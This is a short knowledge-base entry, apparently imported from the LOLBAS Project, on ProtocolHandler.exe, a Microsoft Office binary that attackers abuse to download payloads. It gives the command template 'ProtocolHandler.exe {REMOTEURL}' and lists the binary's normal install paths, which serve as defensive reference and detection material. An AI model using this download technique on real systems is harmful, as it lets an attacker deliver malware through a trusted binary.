---
title: "ProtocolHandler.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download]
---
# ProtocolHandler.exe

Microsoft Office binary

## How attackers use it
- **Download** (T1105): Downloads payload from remote server
  `ProtocolHandler.exe {REMOTEURL}`

## Normal locations
- `C:\Program Files (x86)\Microsoft Office 16\ClientX86\Root\Office16\ProtocolHandler.exe`
- `C:\Program Files\Microsoft Office 16\ClientX64\Root\Office16\ProtocolHandler.exe`
- `C:\Program Files (x86)\Microsoft Office\Office16\ProtocolHandler.exe`
- `C:\Program Files\Microsoft Office\Office16\ProtocolHandler.exe`
- `C:\Program Files (x86)\Microsoft Office 15\ClientX86\Root\Office15\ProtocolHandler.exe`
- `C:\Program Files\Microsoft Office 15\ClientX64\Root\Office15\ProtocolHandler.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
